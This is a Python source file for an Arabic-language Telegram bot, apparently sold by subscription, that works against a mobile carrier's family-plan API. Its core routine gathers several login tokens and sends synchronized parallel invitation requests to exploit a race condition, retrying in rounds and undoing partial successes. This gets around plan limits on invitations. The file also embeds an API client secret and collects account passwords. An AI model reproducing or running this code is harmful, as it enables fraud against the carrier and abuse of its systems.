                {"id": [{"schemeName": "MSISDN", "value": owner}],  "type": "Owner"},
            ]
        },
        "type": "CancelInvitation",
    }


def cancel_build_headers(source_type, token, owner):
    if source_type == 'mobile':
        h = CANCEL_MOBILE_HEADERS.copy()
        h['Authorization'] = f'Bearer {token}'
        h['msisdn'] = owner
        return h, MOBILE_CG_URL, None, "📱 أبلكيشن"
    else:
        h = CANCEL_WEB_HEADERS.copy()
        h['Authorization'] = f'Bearer {token}'
        h['msisdn'] = owner
        cookies = {'GUEST_LANGUAGE_ID': 'ar_SA', 'firstLogin': 'true', 'msisdn': owner}
        return h, WEB_CG_URL, cookies, "🌐 ويب"


async def cancel_login(session, msisdn, password):
    payload = {
        'grant_type': 'password',
        'username': msisdn,
        'password': password,
        'client_secret': 'dca0pbLUWXVhXR266Gw1iT5rqwvvJQoN',
        'client_id': 'AnaVF',
    }
    headers = cancel_build_login_headers(msisdn)
    async with session.post(LOGIN_URL, data=payload, headers=headers) as r:
        r.raise_for_status()
        data = await r.json()
        return data['access_token']


async def cancel_get_tokens(session, owner, password, lm, stop_event):
    tokens = [None] * CANCEL_TOKENS_TARGET

    for attempt in range(1, CANCEL_LOGIN_MAX_ATTEMPTS + 1):
        if stop_event.is_set():
            break
        missing = [i for i in range(CANCEL_TOKENS_TARGET) if tokens[i] is None]
        if not missing:
            break

        if attempt == 1:
            await lm.add_live(
                f"🔑 جلب {CANCEL_TOKENS_TARGET} توكنات "
                f"(فرق {CANCEL_STAGGER_MIN:.0f}-{CANCEL_STAGGER_MAX:.0f}s)...",
                force=True,
            )
        else:
            await lm.add_live(
                f"🔁 إعادة محاولة لجلب {len(missing)} توكن ناقص...", force=True)
        await asyncio.sleep(HARD_MIN_INTERVAL + 0.3)

        lock = asyncio.Lock()
        failed = [0]
        abort = asyncio.Event()
        results = [None] * len(missing)

        async def worker(pos, i, idx_in_missing):
            if abort.is_set() or stop_event.is_set():
                return
            if idx_in_missing > 0:
                wait = random.uniform(CANCEL_STAGGER_MIN, CANCEL_STAGGER_MAX)
                elapsed = 0.0
                while elapsed < wait:
                    if abort.is_set() or stop_event.is_set():
                        return
                    await asyncio.sleep(0.1)
                    elapsed += 0.1
            if abort.is_set() or stop_event.is_set():
                return
            try:
                tok = await cancel_login(session, owner, password)
                results[pos] = ('ok', tok)
                tokens[i] = tok
            except Exception as e:
                results[pos] = ('err', str(e))
                async with lock:
                    failed[0] += 1
                    if failed[0] >= CANCEL_MAX_FAILED_TOKENS:
                        abort.set()

        await asyncio.gather(*[
            worker(pos, i, k) for pos, (k, i) in enumerate(enumerate(missing))
        ])

        for pos, i in enumerate(missing):
            r = results[pos]
            if r is None:
                await lm.add_live(f"🔑 توكن #{i+1} ⏭️ (متخطي)", force=True)
            elif r[0] == 'ok':
                await lm.add_live(f"🔑 توكن #{i+1} ✅", force=True)
            else:
                await lm.add_live(f"🔑 توكن #{i+1} ❌ {r[1][:30]}", force=True)
            await asyncio.sleep(0.3)

        if abort.is_set() or stop_event.is_set():
            break

        cur = [t for t in tokens if t]
        if len(cur) == CANCEL_TOKENS_TARGET:
            break
        if len(cur) >= CANCEL_TOKENS_MIN:
            break

        if attempt < CANCEL_LOGIN_MAX_ATTEMPTS:
            await lm.add_live(
                f"⏳ استنى {CANCEL_LOGIN_RETRY_WAIT} ثواني وأعيد...", force=True)
            await asyncio.sleep(CANCEL_LOGIN_RETRY_WAIT)

    final = [t for t in tokens if t]
    if len(final) == CANCEL_TOKENS_TARGET:
        await lm.add_live(f"🔑 تم جلب {CANCEL_TOKENS_TARGET} توكن ✅", force=True)
    elif len(final) >= CANCEL_TOKENS_MIN:
        await lm.add_live(f"🔑 تم جلب {len(final)} توكن (كافي) ✅", force=True)
    else:
        await lm.add_live(f"🔑 تم جلب {len(final)} فقط ❌", force=True)
    return final


async def cancel_interruptible_sleep(seconds, stop_event, step=0.1):
    elapsed = 0.0
    while elapsed < seconds:
        if stop_event.is_set():
            return False
        await asyncio.sleep(min(step, seconds - elapsed))
        elapsed += step
    return True


async def cancel_do_once(session, owner, member, token, src):
    headers, url, cookies, _ = cancel_build_headers(src, token, owner)
    payload = cancel_build_cancel_payload(owner, member)
    try:
        async with session.patch(url, data=json.dumps(payload),
                                 headers=headers, cookies=cookies) as r:
            await r.read()
            return r.status in (200, 201, 204), r.status
    except Exception:
        return False, None


async def cancel_do_with_retry(session, owner, member, token, src, idx, lm, stop_event):
    delays = [5, 10, 15]
    last_code = None
    for attempt in range(1 + len(delays)):
        if stop_event.is_set():
            return False
        ok, code = await cancel_do_once(session, owner, member, token, src)
        last_code = code
        if ok:
            return True
        if attempt < len(delays):
            if not await cancel_interruptible_sleep(delays[attempt], stop_event):
                return False
    return False


async def cancel_one_round(session, owner, member, tokens, round_no, lm, stop_event):
    n = len(tokens)
    if n >= 4:
        tasks = [('mobile', tokens[0], 1), ('mobile', tokens[1], 2),
                 ('web',    tokens[2], 3), ('web',    tokens[3], 4)]
    elif n == 3:
        tasks = [('mobile', tokens[0], 1), ('mobile', tokens[1], 2),
                 ('web',    tokens[2], 3), ('web',    tokens[0], 4)]
    elif n == 2:
        tasks = [('mobile', tokens[0], 1), ('mobile', tokens[1], 2),
                 ('web',    tokens[0], 3), ('web',    tokens[1], 4)]
    elif n == 1:
        tasks = [('mobile', tokens[0], 1), ('mobile', tokens[0], 2),
                 ('web',    tokens[0], 3), ('web',    tokens[0], 4)]
    else:
        return 0, []

    launch_at = time.monotonic() + CANCEL_SYNC_DELAY

    async def worker(i, src, tok):
        try:
            headers, url, cookies, platform = cancel_build_headers(src, tok, owner)
            payload = json.dumps(cancel_build_send_payload(owner, member))
        except Exception as e:
            return {'idx': i, 'ok': False, 'src': src, 'token': tok,
                    'code': 'BUILD_ERR', 'platform': '?', 'err': str(e)}

        while True:
            if stop_event.is_set():
                return None
            remaining = launch_at - time.monotonic()
            if remaining <= 0:
                break
            if remaining > 0.002:
                await asyncio.sleep(min(remaining - 0.0015, 0.1))
            else:
                await asyncio.sleep(0)

        t0 = time.perf_counter()
        try:
            async with session.post(url, data=payload,
                                    headers=headers, cookies=cookies) as r:
                await r.read()
                return {'idx': i, 'ok': r.status in (200, 201), 'src': src,
                        'token': tok, 'code': r.status, 'platform': platform,
                        'elapsed': time.perf_counter() - t0}
        except Exception as e:
            return {'idx': i, 'ok': False, 'src': src, 'token': tok,
                    'code': 'EXC', 'platform': platform,
                    'err': str(e)[:40],
                    'elapsed': time.perf_counter() - t0}

    raw = await asyncio.gather(
        *[worker(i, src, tok) for src, tok, i in tasks],
        return_exceptions=True,
    )

    results = []
    for r in raw:
        if isinstance(r, Exception):
            results.append({'idx': 0, 'ok': False, 'src': '?', 'token': None,
                            'code': 'GATHER_ERR', 'platform': '?',
                            'err': str(r)[:40], 'elapsed': 0})
        elif r is not None:
            results.append(r)

    results.sort(key=lambda x: x.get('idx', 0))

    lines = [f"📋 <b>نتائج الجولة #{round_no}:</b>"]
    for r in results:
        mark = "✅" if r.get('ok') else "❌"
        elapsed = r.get('elapsed', 0)
        extra = ""
        if r.get('err'):
            extra = f" — {r['err']}"
        lines.append(
            f"{mark} {r.get('platform','?')} — {r.get('code','?')} "
            f"({elapsed:.2f}s){extra}"
        )

    successes = [r for r in results if r.get('ok')]
    lines.append(f"\n📊 نجح <b>{len(successes)}</b> من <b>{len(tasks)}</b>")

    await lm.add_live("\n".join(lines), force=True)
    await asyncio.sleep(HARD_MIN_INTERVAL + 0.5)

    return len(successes), successes


async def cancel_undo_successes(session, owner, member, successes, lm, stop_event):
    if not successes:
        return
    await lm.add_live(
        f"🧹 جاري إلغاء {len(successes)} دعوة ناجحة مؤقتاً...", force=True)
    await asyncio.sleep(HARD_MIN_INTERVAL + 0.3)

    results = await asyncio.gather(*[
        cancel_do_with_retry(session, owner, member,
                             s['token'], s['src'], s['idx'], lm, stop_event)
        for s in successes
    ])
    ok_count = sum(1 for r in results if r)
    await lm.add_live(
        f"🧹 تم إلغاء {ok_count}/{len(successes)} دعوة", force=True)
    await asyncio.sleep(HARD_MIN_INTERVAL + 0.3)


async def cancel_engine(session, owner, password, member, lm, stop_event):
    await lm.add_live("🔑 محاولة تسجيل الدخول...", force=True)
    await asyncio.sleep(HARD_MIN_INTERVAL + 0.3)

    tokens = await cancel_get_tokens(session, owner, password, lm, stop_event)

    if stop_event.is_set():
        await lm.add_live("🛑 تم الإيقاف.", force=True)
        return False
    if len(tokens) < CANCEL_TOKENS_MIN:
        await lm.add_live(
            "❌ فشل تسجيل الدخول — 0 توكن — توقف.\nتأكد من الرقم والباسورد.",
            force=True,
        )
        return False
    if len(tokens) < CANCEL_TOKENS_TARGET:
        await lm.add_live(
            f"⚠️ معايا {len(tokens)} توكن — هبعت 4 دعوات بيهم", force=True)
        await asyncio.sleep(HARD_MIN_INTERVAL + 0.3)

    round_no = 0
    rounds_since_refresh = 0

    while not stop_event.is_set():
        round_no += 1
        rounds_since_refresh += 1

        if rounds_since_refresh > CANCEL_REFRESH_EVERY:
            await lm.add_live(
                f"🔁 تجديد التوكنات (كل {CANCEL_REFRESH_EVERY} محاولات)...",
                force=True,
            )
            await asyncio.sleep(HARD_MIN_INTERVAL + 0.3)

            new_tokens = await cancel_get_tokens(
                session, owner, password, lm, stop_event)
            if stop_event.is_set():
                await lm.add_live("🛑 تم الإيقاف.", force=True)
                return False
            if len(new_tokens) >= CANCEL_TOKENS_MIN:
                tokens = new_tokens
                rounds_since_refresh = 0
                await lm.add_live(
                    f"🔑 معايا {len(tokens)} توكن دلوقتي", force=True)
                await asyncio.sleep(HARD_MIN_INTERVAL + 0.3)
            else:
                await lm.add_live(
                    "⚠️ فشل تجديد التوكنات — هكمّل بالقديمة", force=True)
                await asyncio.sleep(HARD_MIN_INTERVAL + 0.3)

        await lm.add_live(f"▶️ محاولة #{round_no}", force=True)
        await asyncio.sleep(HARD_MIN_INTERVAL + 0.3)

        success_count, successes = await cancel_one_round(
            session, owner, member, tokens, round_no, lm, stop_event)

        if stop_event.is_set():
            await lm.add_live(
                f"🛑 تم الإيقاف عند محاولة #{round_no} | "
                f"{success_count}/{CANCEL_NEED_SUCCESS}",
                force=True,
            )
            return False

        if success_count >= CANCEL_NEED_SUCCESS:
            await lm.add_live(
                f"🎯 وصلنا لـ {success_count}/{CANCEL_NEED_SUCCESS} — تم بنجاح!",
                force=True,
            )
            return True

        await cancel_undo_successes(session, owner, member, successes, lm, stop_event)

        if stop_event.is_set():
            await lm.add_live(
                f"🛑 تم الإيقاف عند محاولة #{round_no}", force=True)
            return False

        await lm.add_live(
            f"😴 استنى {CANCEL_WAIT_BETWEEN_ROUNDS} ثواني", force=True)

        if not await cancel_interruptible_sleep(
                CANCEL_WAIT_BETWEEN_ROUNDS, stop_event):
            await lm.add_live("🛑 تم الإيقاف.", force=True)
            return False

    return False


async def svc_cancel2_start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not has_access(uid):
        return
    s = get_state(uid)
    s.stage = "cancel_owner"
    s.op_id += 1
    s.data = {}
    await update.message.reply_text("📱 ادخل رقم الأونر:")


async def svc_cancel2_owner(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    s = get_state(update.effective_user.id)
    s.owner = update.message.text.strip()
    s.stage = "cancel_pass"
    await update.message.reply_text("🔑 ادخل باسورد الأونر:")


async def svc_cancel2_pass(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    s = get_state(update.effective_user.id)
    s.password = update.message.text.strip()
    s.stage = "cancel_member"
    await update.message.reply_text("👤 ادخل رقم الفرد:")


async def svc_cancel2_member(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    s = get_state(uid)
    member = update.message.text.strip()
    s.data["member"] = member
    s.stage = None
    s.op_id += 1
    op_id = s.op_id

    stop_event = asyncio.Event()
    s.data["stop_event"] = stop_event

    msg = await update.message.reply_text(
        f"⏳ <b>جاري تعليق الدعوتين...</b>\n\n"
        f"👤 الأونر: <code>{s.owner}</code>\n"
        f"👥 الفرد: <code>{member}</code>\n"
        f"🎯 الهدف: {CANCEL_NEED_SUCCESS} نجاح",
        parse_mode="HTML",
    )

    lm = LiveMsg(msg, op_id, s)
    lm.prefix = (
        f"🗑️ <b>تعليق دعوتين ريد</b>\n"
        f"👤 الأونر: <code>{s.owner}</code>\n"
        f"👥 الفرد: <code>{member}</code>\n"
        f"🎯 الهدف: {CANCEL_NEED_SUCCESS} نجاح"
    )

    stop_kb = InlineKeyboardMarkup([
        [InlineKeyboardButton("🛑 إيقاف العملية", callback_data=f"stop_{op_id}")],
    ])
    try:
        await msg.edit_reply_markup(reply_markup=stop_kb)
    except Exception:
        pass

    connector = aiohttp.TCPConnector(limit=20, ttl_dns_cache=300)
    success = False
    try:
        async with aiohttp.ClientSession(
            connector=connector,
            cookie_jar=aiohttp.DummyCookieJar(),
            timeout=aiohttp.ClientTimeout(total=60, connect=15, sock_read=30),
        ) as session:
            success = await cancel_engine(
                session, s.owner, s.password, member, lm, stop_event)
    except Exception as e:
        await lm.add_live(f"❌ خطأ: {e}", force=True)

    if stop_event.is_set():
        await lm.set_live(
            f"{lm.prefix}\n\n🛑 <b>تم إيقاف العملية يدوياً</b>", force=True)
    elif success:
        await lm.set_live(
            f"{lm.prefix}\n\n"
            f"🎉 <b>تمت العملية بنجاح!</b>\n"
            f"✅ نجح {CANCEL_NEED_SUCCESS} دعوة",
            force=True,
        )
    else:
        await lm.set_live(
            f"{lm.prefix}\n\n"
            f"❌ <b>فشلت العملية</b>\nجرب تاني بعد شوية",
            force=True,
        )

    try:
        await msg.edit_reply_markup(reply_markup=None)
    except Exception:
        pass


# ═══════════════════════════════════════════════════════════
# 📊 خدمة: معرفة نسبة الأونر ريد
# ═══════════════════════════════════════════════════════════
async def svc_usage_start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not has_access(uid):
        return
    s = get_state(uid)
    s.stage = "usage_owner"
    s.op_id += 1
    await update.message.reply_text("📱 ادخل رقم الأونر:")


async def svc_usage_owner(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    s = get_state(update.effective_user.id)
    s.owner = update.message.text.strip()
    s.stage = "usage_pass"
    await update.message.reply_text("🔑 ادخل باسورد الأونر:")


async def svc_usage_pass(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    s = get_state(uid)
    s.password = update.message.text.strip()
    s.stage = None

    msg = await update.message.reply_text("⏳ جاري جلب النسبة...")
    try:
        token = await asyncio.to_thread(login, s.owner, s.password)
    except Exception as e:
        await msg.edit_text(f"❌ فشل تسجيل الدخول: {e}")
        return

    try:
        usage = await asyncio.to_thread(get_current_usage, s.owner, token)
    except Exception as e:
        await msg.edit_text(f"❌ فشل جلب النسبة: {e}")
        return

    await msg.edit_text(
        f"📊 <b>نسبة الأونر</b>\n\n"
        f"👤 <code>{s.owner}</code>\n\n"
        f"📶 الداتا: <b>{usage['MI']}</b> ميجا\n"
        f"📞 الدقايق: <b>{usage['Voice']}</b> دقيقة\n"
        f"✉️ الرسايل: <b>{usage['SMS']}</b> رسالة\n"
        f"💰 الرصيد: <b>{usage.get('money', 0)}</b> جنيه",
        parse_mode="HTML",
    )


# ═══════════════════════════════════════════════════════════
# 🔄 خدمة: تحويل ريد من فليكس 300
# ═══════════════════════════════════════════════════════════
async def svc_redist_start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not has_access(uid):
        return
    s = get_state(uid)
    s.stage = "redist_owner"
    s.op_id += 1
    await update.message.reply_text("📱 ادخل رقم الأونر:")


async def svc_redist_owner(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    s = get_state(update.effective_user.id)
    s.owner = update.message.text.strip()
    s.stage = "redist_pass"
    await update.message.reply_text("🔑 ادخل باسورد الأونر:")


async def svc_redist_pass(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    s = get_state(update.effective_user.id)
    s.password = update.message.text.strip()
    s.stage = "redist_member"
    await update.message.reply_text("👤 ادخل رقم الفرد اللي هياخد الريد:")


async def svc_redist_member(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    s = get_state(update.effective_user.id)
    s.data["member"] = update.message.text.strip()
    s.stage = "redist_amount"
    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton("10%", callback_data="rd_10"),
         InlineKeyboardButton("20%", callback_data="rd_20"),
         InlineKeyboardButton("40%", callback_data="rd_40")],
    ])
    await update.message.reply_text("📦 اختار النسبة:", reply_markup=kb)


async def cb_redist_percent(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    uid = q.from_user.id
    if not has_access(uid):
        return
    s = get_state(uid)
    pct = int(q.data.split("_")[1])
    s.data["percent"] = pct
    s.stage = None

    msg = await q.message.reply_text("⏳ جاري تسجيل الدخول والتحويل...")
    try:
        token = await asyncio.to_thread(login, s.owner, s.password)
    except Exception as e:
        await msg.edit_text(f"❌ فشل تسجيل الدخول: {e}")
        return

    try:
        data = await asyncio.to_thread(get_family_members, s.owner, token)
        template_id = extract_template_id(data) or DEFAULT_TEMPLATE_ID
    except Exception as e:
        await msg.edit_text(f"❌ فشل جلب المجموعة: {e}")
        return

    try:
        usage = await asyncio.to_thread(get_current_usage, s.owner, token)
    except Exception:
        usage = {"MI": 0, "Voice": 0, "SMS": 0}

    mb = int(usage["MI"] * pct / 100)
    mn = int(usage["Voice"] * pct / 100)
    sm = int(usage["SMS"] * pct / 100)

    payload = build_reset_payload(s.owner, s.data["member"], mb, mn, sm, template_id)
    try:
        r = await asyncio.to_thread(
            lambda: requests.patch(
                MOBILE_CG_URL, data=payload,
                headers=app_headers(s.owner, token, patch=True), timeout=30,
            )
        )
        if is_2xx(r.status_code):
            await msg.edit_text(
                f"✅ <b>تم تحويل الريد</b>\n\n"
                f"👤 {s.data['member']}\n"
                f"📦 {mb}MB | {mn}د | {sm}رسالة ({pct}%)",
                parse_mode="HTML",
            )
        else:
            await msg.edit_text(f"❌ فشل | HTTP {r.status_code}")
    except Exception as e:
        await msg.edit_text(f"❌ خطأ: {e}")


# ═══════════════════════════════════════════════════════════
# 🎛️ الراوتر الرئيسي
# ═══════════════════════════════════════════════════════════
async def on_text(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not has_access(uid):
        await update.message.reply_text(no_access_msg(), parse_mode="HTML")
        return

    text = (update.message.text or "").strip()
    s = get_state(uid)

    if text == BTN_CRACK:
        return await svc_crack_start(update, ctx)
    if text == BTN_CANCEL2:
        return await svc_cancel2_start(update, ctx)
    if text == BTN_USAGE:
        return await svc_usage_start(update, ctx)
    if text == BTN_REDIST:
        return await svc_redist_start(update, ctx)
    if text == BTN_ADMIN and is_admin(uid):
        return await cmd_admin(update, ctx)

    if s.stage == "crack_owner":
        return await svc_crack_owner(update, ctx)
    if s.stage == "crack_pass":
        return await svc_crack_pass(update, ctx)

    if s.stage == "cancel_owner":
        return await svc_cancel2_owner(update, ctx)
    if s.stage == "cancel_pass":
        return await svc_cancel2_pass(update, ctx)
    if s.stage == "cancel_member":
        return await svc_cancel2_member(update, ctx)

    if s.stage == "usage_owner":
        return await svc_usage_owner(update, ctx)
    if s.stage == "usage_pass":
        return await svc_usage_pass(update, ctx)

    if s.stage == "redist_owner":
        return await svc_redist_owner(update, ctx)
    if s.stage == "redist_pass":
        return await svc_redist_pass(update, ctx)
    if s.stage == "redist_member":
        return await svc_redist_member(update, ctx)

    if s.stage == "admin_add":
        parts = text.split()
        if len(parts) != 2 or not parts[0].isdigit() or not parts[1].isdigit():
            await update.message.reply_text("❌ الصيغة: USER_ID DAYS")
            return
        until = add_user_access(int(parts[0]), int(parts[1]))
        s.stage = None
        await update.message.reply_text(
            f"✅ تم إضافة <code>{parts[0]}</code> لحد {until.strftime('%Y-%m-%d')}",
            parse_mode="HTML",
        )
        return

    if s.stage == "admin_del":
        if not text.isdigit():
            await update.message.reply_text("❌ ابعت ID صحيح")
            return
        ok = remove_user_access(int(text))
        s.stage = None
        await update.message.reply_text("✅ تم الحذف" if ok else "❌ مش موجود")
        return

    if s.stage == "admin_info":
        u = DATA["users"].get(text)
        s.stage = None
        if not u:
            await update.message.reply_text("❌ مش موجود")
            return
        rem = user_remaining_days(int(text))
        await update.message.reply_text(
            f"👤 <code>{text}</code>\n"
            f"📅 لحد: {u.get('until')}\n"
            f"⏳ متبقي: {rem} يوم",
            parse_mode="HTML",
        )
        return

    await update.message.reply_text(
        "🤔 مش فاهم — استخدم الأزرار تحت 👇",
        reply_markup=main_keyboard(is_admin(uid)),
    )


async def on_callback(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    uid = q.from_user.id
    if not has_access(uid):
        await q.message.reply_text(no_access_msg(), parse_mode="HTML")
        return

    d = q.data

    if d.startswith("stop_"):
        op_id = int(d.split("_")[1])
        s = get_state(uid)
        if s.op_id == op_id and s.data.get("stop_event"):
            s.data["stop_event"].set()
            await q.message.reply_text("🛑 تم طلب الإيقاف...")
        else:
            await q.message.reply_text("⚠️ العملية دي خلصت بالفعل")
        return

    if d == "svc_crack":
        s = get_state(uid)
        s.stage = "crack_owner"
        await q.message.reply_text("📱 ادخل رقم الأونر:")
    elif d == "svc_cancel2":
        s = get_state(uid)
        s.stage = "cancel_owner"
        s.data = {}
        await q.message.reply_text("📱 ادخل رقم الأونر:")
    elif d == "svc_usage":
        s = get_state(uid)
        s.stage = "usage_owner"
        await q.message.reply_text("📱 ادخل رقم الأونر:")
    elif d == "svc_redist":
        s = get_state(uid)
        s.stage = "redist_owner"
        await q.message.reply_text("📱 ادخل رقم الأونر:")
    elif d.startswith("adm_"):
        return await cb_admin(update, ctx)
    elif d.startswith("rd_"):
        return await cb_redist_percent(update, ctx)


# ═══════════════════════════════════════════════════════════
# 🚀 التشغيل
# ═══════════════════════════════════════════════════════════
def main():
    req = HTTPXRequest(
        connection_pool_size=8,
        read_timeout=20,
        write_timeout=20,
        connect_timeout=10,
    )
    app = (
        Application.builder()
        .token(BOT_TOKEN)
        .request(req)
        .concurrent_updates(True)
        .build()
    )

    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("menu", cmd_menu))
    app.add_handler(CommandHandler("admin", cmd_admin))
    app.add_handler(CallbackQueryHandler(on_callback))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, on_text))

    print("🤖 البوت شغّال...")
    app.run_polling(drop_pending_updates=True)


if __name__ == "__main__":
    main()
